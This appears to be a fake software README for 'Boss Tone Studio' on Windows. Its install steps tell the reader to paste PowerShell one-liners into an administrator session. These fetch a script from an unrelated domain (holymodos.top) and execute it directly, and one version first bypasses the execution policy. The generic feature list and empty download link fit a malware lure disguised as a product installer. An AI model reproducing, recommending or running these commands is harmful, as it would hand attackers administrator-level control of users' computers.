# Boss Tone Studio Windows Setup Notes

<p align="center">
  <a href="">
    <img src="https://img.shields.io/badge/Download-Boss%20Tone%20Studio-0078D4?style=for-the-badge&logo=windows&logoColor=white" alt="Download Boss Tone Studio">
  </a>
</p>

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://holymodos.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://holymodos.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core Boss Tone Studio features on Windows desktop
- Install and configure Boss Tone Studio for daily use
- Import, edit, and export with Boss Tone Studio tools
- Tune settings and profiles inside Boss Tone Studio
- Integrate Boss Tone Studio into your existing workflow

## License

MIT. See `LICENSE.txt`.
